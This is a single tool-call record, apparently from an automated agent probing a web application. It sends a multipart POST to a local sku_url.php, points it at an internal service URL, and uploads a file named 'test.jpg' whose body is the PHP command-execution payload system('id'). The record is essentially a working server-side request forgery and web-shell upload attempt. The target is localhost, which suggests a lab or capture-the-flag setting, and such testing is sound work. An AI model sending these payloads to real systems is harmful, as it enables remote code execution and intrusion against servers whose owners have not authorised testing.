# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test if sending a raw HTTP POST packet with proper Content-Type and binary JPG body to /sku_process via proxy changes the response from 'No data received.'","directly_call_identifier":"internal_api_process_raw_packet","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"------WebKitFormBoundary7MA4YWxkTrZu0gW\r\nContent-Disposition: form-data; name=\"url\"\r\n\r\nhttp://127.0.0.1:4455/sku_process\r\n------WebKitFormBoundary7MA4YWxkTrZu0gW\r\nContent-Disposition: form-data; name=\"data\"; filename=\"test.jpg\"\r\nContent-Type: image/jpeg\r\n\r\n\u003c?php system('id'); ?\u003e\r\n------WebKitFormBoundary7MA4YWxkTrZu0gW--","content-type":"multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW","method":"POST","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

